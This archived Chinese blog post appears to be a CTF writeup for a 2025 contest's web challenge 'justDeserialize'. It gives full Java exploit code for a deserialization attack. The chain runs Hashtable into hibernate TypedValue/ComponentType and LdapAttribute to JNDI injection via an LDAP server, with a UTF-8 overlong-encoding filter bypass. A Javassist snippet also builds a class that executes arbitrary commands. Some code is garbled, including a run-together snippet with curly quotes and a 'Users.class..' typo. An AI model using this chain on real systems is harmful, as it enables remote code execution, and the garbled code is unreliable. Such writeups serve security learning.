---
title: 软件系统安全赛2025华东赛区半决赛wp-web
author: Potatowo
blog_name: Potatowo
blog_url: https://blog.potatowo.top/
source_url: https://blog.potatowo.top/2025/03/23/%E8%BD%AF%E4%BB%B6%E7%B3%BB%E7%BB%9F%E5%AE%89%E5%85%A8%E8%B5%9B2025%E5%8D%8E%E4%B8%9C%E8%B5%9B%E5%8C%BA%E5%8D%8A%E5%86%B3%E8%B5%9Bwp-web
published_at: '2025-03-23'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: 其实就一道题hhhhh
license: 版权归原作者所有
content_hash: sha256:0c32061eb91dffc039999c7c43334ffd8b4c3381ca4bfc5f11fff004950d2c50
---

> **原文标题**：软件系统安全赛2025华东赛区半决赛wp-web
> **作者 / 博客**：Potatowo（[Potatowo](https://blog.potatowo.top/)）
> **原文链接**：<https://blog.potatowo.top/2025/03/23/%E8%BD%AF%E4%BB%B6%E7%B3%BB%E7%BB%9F%E5%AE%89%E5%85%A8%E8%B5%9B2025%E5%8D%8E%E4%B8%9C%E8%B5%9B%E5%8C%BA%E5%8D%8A%E5%86%B3%E8%B5%9Bwp-web>
> **发布日期**：2025-03-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 总结

和java死磕了一下午，还好队友够给力，最后进了决赛~

用tabby找到一个LdapAttribute类

已经能getter调用了，并且jndi打ldap反序列化本地已经jdk高版本下通了，但是之前打jndi都没用过LdapAttribute这玩意，（最气的是ldap服务器那边已经受到了请求）遂无产出（哭

赛后马上上网搜这个类，还真有在jndi里的打法！<https://xz.aliyun.com/spa/#/news/8630>

对比了下自己的exp，就差了一个字符串`a//b`

![](./images/01.webp)

回到酒店马上加上它，生成payload:

boom！

![](./images/02.webp)

害，于是赛后抢个首发文章告慰自己吧，，

**再后记：原来没禁jdbcrowimpl啊！！！！**

## justDeserialize题解

题目给了个路由/read，简单扫一眼，做了一些过滤后调用他自己的ObjectStream来反序列化

![](./images/03.webp)

自定义的ObjectStream通过readResolve()进行过滤，从黑名单中读取被ban的类

![](./images/04.webp)

贴出黑名单，基本上通用的一些链子都被禁了，甚至非常常用的HashMap都被禁了

```stylus
javax.management.BadAttributeValueExpException
com.sun.org.apache.xpath.internal.objects.XString
java.rmi.MarshalledObject
java.rmi.activation.ActivationID
javax.swing.event.EventListenerList
java.rmi.server.RemoteObject
javax.swing.AbstractAction
javax.swing.text.DefaultFormatter
java.beans.EventHandler
java.net.Inet4Address
java.net.Inet6Address
java.net.InetAddress
java.net.InetSocketAddress
java.net.Socket
java.net.URL
java.net.URLStreamHandler
com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl
java.rmi.registry.Registry
java.rmi.RemoteObjectInvocationHandler
java.rmi.server.ObjID
java.lang.System
javax.management.remote.JMXServiceUR
javax.management.remote.rmi.RMIConnector
java.rmi.server.RemoteObject
java.rmi.server.RemoteRef
javax.swing.UIDefaults$TextAndMnemonicHashMap
java.rmi.server.UnicastRemoteObject
java.util.Base64
java.util.Comparator
java.util.HashMap
java.util.logging.FileHandler
java.security.SignedObject
javax.swing.UIDefaults
```

题目的依赖中存在hibernate漏洞版本，在HashMap被禁了的情况下如何调用到hibernate链的入口点hashCode()呢？

（其实hibernate依赖中的TypedValue自己的readObject()中就按理来说能走触发点getHashCode()，但是当时学的时候一直不明白为什么实际上是走不进去的）

HashMap被禁的情况下，也是比较容易就想到他的另一个兄弟HashTable了，为了保证键的唯一性，大概率会有对key求hashCode的过程

xxxxxxxxxx     public static byte[] getEvilBytes(String cmd) throws Exception{        ClassPool classPool = ClassPool.getDefault();        CtClass ctClass = classPool.makeClass(“evil”);        String code = “{java.lang.Runtime.getRuntime().exec("“+cmd+”");}”;        ctClass.setSuperclass(classPool.get(AbstractTranslet.class.getName()));        CtConstructor constructor = ctClass.makeClassInitializer();        constructor.insertBefore(code);//       ctClass.writeFile();        return ctClass.toBytecode();   }​​​​public static byte[] getEvilBytes(String cmd) throws Exception {    ClassPool classPool = ClassPool.getDefault();    CtClass ctClass = classPool.makeClass(“evil”);​    // 设置父类为 AbstractTranslet    CtClass abstractTransletClass = classPool.get(AbstractTranslet.class.getName());    ctClass.setSuperclass(abstractTransletClass);​    // 编写恶意代码    String code = “{“                + “ namesArray = new String[]{"hello"};”  // 初始化 namesArray                + “ java.lang.Runtime.getRuntime().exec("“ + cmd + “");”  // 执行命令                + “}”;​    // 创建构造器    CtConstructor constructor = new CtConstructor(new CtClass[]{}, ctClass);    constructor.setBody(“{ super(); “ + code + “ }”);  // 调用父类构造器，并初始化字段    ctClass.addConstructor(constructor);​    // 写入字节码到文件    ctClass.writeFile();​    // 返回字节码    return ctClass.toBytecode();}​java

从readObject简单跟了下

![](./images/05.webp)

然后再到reconstitutionPut()方法

![](./images/06.webp)

最后真的在其中找到了hashCode()的调用！

![](./images/07.webp)

创了个Users测试类

```java
package com.ctf;

import java.io.Serializable;

public class Users implements Serializable {
    String name;

    public String getName() throws Exception{
        Runtime.getRuntime().exec("calc");
        return name;
    }

    public void setName(String name) {
        this.name = name;
    }
}
```

然后用HashTable替代HashMap，接上hibernate的链子

成功出现计算器弹出，调用了Users的getter

```java
package com.ctf;

import com.zaxxer.hikari.HikariConfig;
import com.zaxxer.hikari.HikariDataSource;
import org.apache.catalina.UserDatabase;
import org.apache.catalina.realm.UserDatabaseRealm;
import org.apache.catalina.session.DataSourceStore;
import org.hibernate.engine.spi.TypedValue;
import org.hibernate.property.access.spi.Getter;
import org.hibernate.property.access.spi.GetterMethodImpl;
import org.hibernate.tuple.component.AbstractComponentTuplizer;
import org.hibernate.tuple.component.PojoComponentTuplizer;
import org.hibernate.type.ComponentType;
import org.springframework.boot.jdbc.metadata.CommonsDbcp2DataSourcePoolMetadata;
import sun.reflect.ReflectionFactory;

import javax.naming.CompositeName;
import javax.naming.InitialContext;
import javax.naming.spi.NamingManager;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.*;

public class Main {
    public static void main(String[] args) throws Exception {

        Hashtable hashtable = new Hashtable();

        ComponentType componentType = (ComponentType) createObjWithoutConstructor(ComponentType.class);

        setField(componentType,"propertySpan",2);

        Users users = new Users();

        TypedValue typedValue = new TypedValue(componentType,users);

        PojoComponentTuplizer pojoComponentTuplizer = (PojoComponentTuplizer) createObjWithoutConstructor(PojoComponentTuplizer.class);

        Class<?> c = AbstractComponentTuplizer.class;
        Field field = c.getDeclaredField("getters");
        field.setAccessible(true);
        field.set(pojoComponentTuplizer,new Getter[]{new GetterMethodImpl(Object.class,"qwq", Users.class..getDeclaredMethod("getName"))});

        setField(componentType,"componentTuplizer",pojoComponentTuplizer);

        hashtable.put(1,111);

        Field tableField = Hashtable.class.getDeclaredField("table");
        tableField.setAccessible(true);
        Object[] table = (Object[]) tableField.get(hashtable);
        for (Object entry: table){
            if (entry != null){
                setField(entry,"key",typedValue);
            }
        }

        String string = Base64.getEncoder().encodeToString(ser(hashtable));

        System.out.println(string);

        unser(Base64.getDecoder().decode(string));

    }
    public static <T> T createObjWithConstructor (Class<T> clazz,Class<? super T> superClazz,Class<?>[] argsTypes,Object[] argsValues) throws Exception{
        Constructor<?super T> constructor = superClazz.getDeclaredConstructor(argsTypes);
        constructor.setAccessible(true);
        Constructor<?> constructor1 = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return (T) constructor1.newInstance(argsValues);
    }
    public static void setField(Object object,String fieldName,Object value) throws Exception{
        Class<?> c = object.getClass();
        Field field = c.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(object,value);
    }
    public static Object createObjWithoutConstructor(Class clazz) throws Exception{
        ReflectionFactory reflectionFactory = ReflectionFactory.getReflectionFactory();
        Constructor<Object> constructor = Object.class.getDeclaredConstructor();
        Constructor<?> constructor1 = reflectionFactory.newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return constructor1.newInstance();
    }
    public static byte[] ser(Object o) throws Exception{
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        objectOutputStream.writeObject(o);
        return byteArrayOutputStream.toByteArray();
    }

    public static Object unser(byte[] bytes) throws Exception{
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        return objectInputStream.readObject();
    }

}
```

到此即可调用任意getter了，找可利用的getter，那就是tabby的强项了

这个众星捧月的lookup就是我们今天的主角，它正是进行jndi注入的关键

![](./images/08.webp)

保证同时实现Serializable接口的前提下，我相中了 `com.sun.jndi.ldap.LdapAttribute`这个类

**后记来了：这里根本没禁止jdbcrowimpl所以可以直接打熟悉的jndi，所以为什么我比赛的时候以为他被禁了（绝望**

![](./images/09.webp)

它有个getAttributeDefinition()方法，其中调用了lookup()，一切似乎都在朝着好的方向发展

![](./images/10.webp)

题目给的环境是需要在jdk11跑的，这么高的版本如何打jndi？

![](./images/11.webp)

当然是使用我们的JavaChains辣！

自己学习的过程中对于打本地Factory研究并不深入（甚至自己只搞过tomcat+el的方式，但是实际上还有许多的链子，使用java chains的话会带来非常大的遍历

题目中有Jackson依赖，我选了这么一条链路

![](./images/12.webp)

在jdk11的环境下jndi打的通

![](./images/13.webp)

接下来就是需要思考如何从LdapAttributegetAttributeDefinition()打到jndi了

接上LdapAttribute，一路按报错添加需要的属性，于是我们的代码有了如下变化：

```java
package com.ctf;

import com.zaxxer.hikari.HikariConfig;
import com.zaxxer.hikari.HikariDataSource;
import org.apache.catalina.UserDatabase;
import org.apache.catalina.realm.UserDatabaseRealm;
import org.apache.catalina.session.DataSourceStore;
import org.hibernate.engine.spi.TypedValue;
import org.hibernate.property.access.spi.Getter;
import org.hibernate.property.access.spi.GetterMethodImpl;
import org.hibernate.tuple.component.AbstractComponentTuplizer;
import org.hibernate.tuple.component.PojoComponentTuplizer;
import org.hibernate.type.ComponentType;
import org.springframework.boot.jdbc.metadata.CommonsDbcp2DataSourcePoolMetadata;
import sun.reflect.ReflectionFactory;

import javax.naming.CompositeName;
import javax.naming.InitialContext;
import javax.naming.spi.NamingManager;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.*;

public class Main {
    public static void main(String[] args) throws Exception {

        Hashtable hashtable = new Hashtable();

        ComponentType componentType = (ComponentType) createObjWithoutConstructor(ComponentType.class);

        setField(componentType,"propertySpan",2);

        Users users = new Users();

        Class c1 = Class.forName("com.sun.jndi.ldap.LdapAttribute");
        Class c2 = Class.forName("javax.naming.directory.BasicAttribute");
//
        Object ldap = createObjWithConstructor(c1,c2,new Class[]{String.class},new Object[]{"test"});
        setField(ldap,"rdn",new CompositeName());
//        setField(ldap,"baseCtx",new InitialContext());

        setField(ldap,"baseCtxURL","ldap://127.0.0.1:50389/");

        TypedValue typedValue = new TypedValue(componentType,ldap);

        PojoComponentTuplizer pojoComponentTuplizer = (PojoComponentTuplizer) createObjWithoutConstructor(PojoComponentTuplizer.class);

        Class<?> c = AbstractComponentTuplizer.class;
        Field field = c.getDeclaredField("getters");
        field.setAccessible(true);
        field.set(pojoComponentTuplizer,new Getter[]{new GetterMethodImpl(Object.class,"qwq", c1.getDeclaredMethod("getAttributeDefinition"))});

        setField(componentType,"componentTuplizer",pojoComponentTuplizer);

        hashtable.put(1,111);

        Field tableField = Hashtable.class.getDeclaredField("table");
        tableField.setAccessible(true);
        Object[] table = (Object[]) tableField.get(hashtable);
        for (Object entry: table){
//            System.out.println(entry);
            if (entry != null){
                setField(entry,"key",typedValue);
            }
        }

        String string = Base64.getEncoder().encodeToString(ser(hashtable));

        System.out.println(string);

        unser(Base64.getDecoder().decode(string));

    }
    public static <T> T createObjWithConstructor (Class<T> clazz,Class<? super T> superClazz,Class<?>[] argsTypes,Object[] argsValues) throws Exception{
        Constructor<?super T> constructor = superClazz.getDeclaredConstructor(argsTypes);
        constructor.setAccessible(true);
        Constructor<?> constructor1 = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return (T) constructor1.newInstance(argsValues);
    }
    public static void setField(Object object,String fieldName,Object value) throws Exception{
        Class<?> c = object.getClass();
        Field field = c.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(object,value);
    }
    public static Object createObjWithoutConstructor(Class clazz) throws Exception{
        ReflectionFactory reflectionFactory = ReflectionFactory.getReflectionFactory();
        Constructor<Object> constructor = Object.class.getDeclaredConstructor();
        Constructor<?> constructor1 = reflectionFactory.newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return constructor1.newInstance();
    }
    public static byte[] ser(Object o) throws Exception{
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
//        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        CustomObjectOutputStream customObjectOutputStream = new CustomObjectOutputStream(byteArrayOutputStream);
//        objectOutputStream.writeObject(o);
        customObjectOutputStream.writeObject(o);
        return byteArrayOutputStream.toByteArray();
    }

    public static Object unser(byte[] bytes) throws Exception{
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        return objectInputStream.readObject();
    }

}
```

然后：

boom！

![](./images/14.webp)

这个小问题在于在反序列化之前，有对序列化流base64解密后的字符串做个简单的检测，这个实际上很好绕，走一个utf-8 Overlong Encoding混淆即可

参考文章<https://www.leavesongs.com/PENETRATION/utf-8-overlong-encoding.html>

![](./images/15.webp)

当然javachains中同样集成了这个功能，（比赛发现这个之前，通过离线文章自己摸索着搓了一个，但是最后的naming死活绕不过去:（（（（）

在javachains中混淆了一下

我们的debugger也是有反应了！

![](./images/16.webp)

javaChains的日志也收到了ldap请求！

![](./images/17.webp)

但是并没有预期的有计算器弹出

脱离web环境，直接尝试进行反序列化，奇怪的报错

（后面就是我在比赛后几个小时在一直折腾的过程了，，，到最后也没折腾出来）

![](./images/18.webp)

赛后参考了下文章，发现只需要在原先的exp中加上一个`"a//b"`字符串即可，具体原理这里不做分析，跟一下就行了，（根本原因在于真正触发jndi注入的点其实不在当时一眼看到的那个lookup()）

![](./images/19.webp)

最终payload：

```java
package com.ctf;

import com.zaxxer.hikari.HikariConfig;
import com.zaxxer.hikari.HikariDataSource;
import org.apache.catalina.UserDatabase;
import org.apache.catalina.realm.UserDatabaseRealm;
import org.apache.catalina.session.DataSourceStore;
import org.hibernate.engine.spi.TypedValue;
import org.hibernate.property.access.spi.Getter;
import org.hibernate.property.access.spi.GetterMethodImpl;
import org.hibernate.tuple.component.AbstractComponentTuplizer;
import org.hibernate.tuple.component.PojoComponentTuplizer;
import org.hibernate.type.ComponentType;
import org.springframework.boot.jdbc.metadata.CommonsDbcp2DataSourcePoolMetadata;
import sun.reflect.ReflectionFactory;

import javax.naming.CompositeName;
import javax.naming.InitialContext;
import javax.naming.spi.NamingManager;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.*;

public class Main {
    public static void main(String[] args) throws Exception {

        Hashtable hashtable = new Hashtable();

        ComponentType componentType = (ComponentType) createObjWithoutConstructor(ComponentType.class);

        setField(componentType,"propertySpan",2);

        Users users = new Users();

        Class c1 = Class.forName("com.sun.jndi.ldap.LdapAttribute");
        Class c2 = Class.forName("javax.naming.directory.BasicAttribute");
//
        Object ldap = createObjWithConstructor(c1,c2,new Class[]{String.class},new Object[]{"test"});
        setField(ldap,"rdn",new CompositeName("a//b"));
//        setField(ldap,"baseCtx",new InitialContext());

        setField(ldap,"baseCtxURL","ldap://127.0.0.1:50389/");

        TypedValue typedValue = new TypedValue(componentType,ldap);

        PojoComponentTuplizer pojoComponentTuplizer = (PojoComponentTuplizer) createObjWithoutConstructor(PojoComponentTuplizer.class);

        Class<?> c = AbstractComponentTuplizer.class;
        Field field = c.getDeclaredField("getters");
        field.setAccessible(true);
        field.set(pojoComponentTuplizer,new Getter[]{new GetterMethodImpl(Object.class,"qwq", c1.getDeclaredMethod("getAttributeDefinition"))});

        setField(componentType,"componentTuplizer",pojoComponentTuplizer);

        hashtable.put(1,111);

        Field tableField = Hashtable.class.getDeclaredField("table");
        tableField.setAccessible(true);
        Object[] table = (Object[]) tableField.get(hashtable);
        for (Object entry: table){
//            System.out.println(entry);
            if (entry != null){
                setField(entry,"key",typedValue);
            }
        }

        String string = Base64.getEncoder().encodeToString(ser(hashtable));

        System.out.println(string);

        unser(Base64.getDecoder().decode(string));

    }
    public static <T> T createObjWithConstructor (Class<T> clazz,Class<? super T> superClazz,Class<?>[] argsTypes,Object[] argsValues) throws Exception{
        Constructor<?super T> constructor = superClazz.getDeclaredConstructor(argsTypes);
        constructor.setAccessible(true);
        Constructor<?> constructor1 = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return (T) constructor1.newInstance(argsValues);
    }
    public static void setField(Object object,String fieldName,Object value) throws Exception{
        Class<?> c = object.getClass();
        Field field = c.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(object,value);
    }
    public static Object createObjWithoutConstructor(Class clazz) throws Exception{
        ReflectionFactory reflectionFactory = ReflectionFactory.getReflectionFactory();
        Constructor<Object> constructor = Object.class.getDeclaredConstructor();
        Constructor<?> constructor1 = reflectionFactory.newConstructorForSerialization(clazz,constructor);
        constructor1.setAccessible(true);
        return constructor1.newInstance();
    }
    public static byte[] ser(Object o) throws Exception{
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
//        ObjectOutputStream objectOutputStream = new ObjectOutputStream(byteArrayOutputStream);
        CustomObjectOutputStream customObjectOutputStream = new CustomObjectOutputStream(byteArrayOutputStream);
//        objectOutputStream.writeObject(o);
        customObjectOutputStream.writeObject(o);
        return byteArrayOutputStream.toByteArray();
    }

    public static Object unser(byte[] bytes) throws Exception{
        ByteArrayInputStream byteArrayInputStream = new ByteArrayInputStream(bytes);
        ObjectInputStream objectInputStream = new ObjectInputStream(byteArrayInputStream);
        return objectInputStream.readObject();
    }

}
```

Utf8OverlongEncoding混淆一下，再发

![](./images/20.webp)
